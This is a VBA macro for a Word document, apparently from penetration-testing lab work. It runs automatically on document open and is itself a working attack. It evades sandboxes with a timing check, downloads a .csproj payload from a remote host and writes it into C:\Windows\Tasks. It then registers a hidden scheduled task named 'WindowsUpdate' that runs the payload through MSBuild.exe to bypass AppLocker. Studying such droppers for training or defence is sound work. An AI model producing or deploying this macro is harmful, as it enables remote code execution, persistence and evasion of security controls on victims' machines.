#If VBA7 Then
    Private Declare PtrSafe Function Sleep Lib "kernel32" (ByVal dwMilliseconds As Long) As Long
#Else
    Private Declare Function Sleep Lib "kernel32" (ByVal dwMilliseconds As Long) As Long
#End If

Sub AutoOpen()
    Exploit
End Sub

Sub Document_Open()
    Exploit
End Sub

Sub Exploit()
    On Error Resume Next
    Dim t As Double
    t = Timer
    Sleep 1000
    If Timer - t < 0.8 Then Exit Sub

    Dim x As Object
    Set x = CreateObject("MSXML2.ServerXMLHTTP")
    x.Open "GET", "http://192.168.49.59:80/applocker_msbuild.csproj", False
    x.send
    If x.Status <> 200 Then Exit Sub
    Dim data() As Byte
    data = x.responseBody
    Set x = Nothing

    Dim ff As Integer
    ff = FreeFile
    Open "C:\Windows\Tasks\update.csproj" For Binary Access Write As #ff
    Put #ff, 1, data
    Close #ff

    Dim svc As Object
    Set svc = CreateObject("Schedule.Service")
    svc.Connect
    Dim folder As Object
    Set folder = svc.GetFolder("\")
    Dim taskDef As Object
    Set taskDef = svc.NewTask(0)
    Dim trigger As Object
    Set trigger = taskDef.Triggers.Create(7)
    trigger.Delay = "PT5S"
    trigger.Enabled = True
    Dim action As Object
    Set action = taskDef.Actions.Create(0)
    action.Path = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe"
    action.Arguments = "C:\Windows\Tasks\update.csproj"
    taskDef.Settings.Enabled = True
    taskDef.Settings.StopIfGoingOnBatteries = False
    taskDef.Settings.DisallowStartIfOnBatteries = False
    taskDef.Settings.Hidden = True
    folder.RegisterTaskDefinition "WindowsUpdate", taskDef, 6, "", "", 3
    Set folder = Nothing
    Set svc = Nothing
    On Error GoTo 0
End Sub
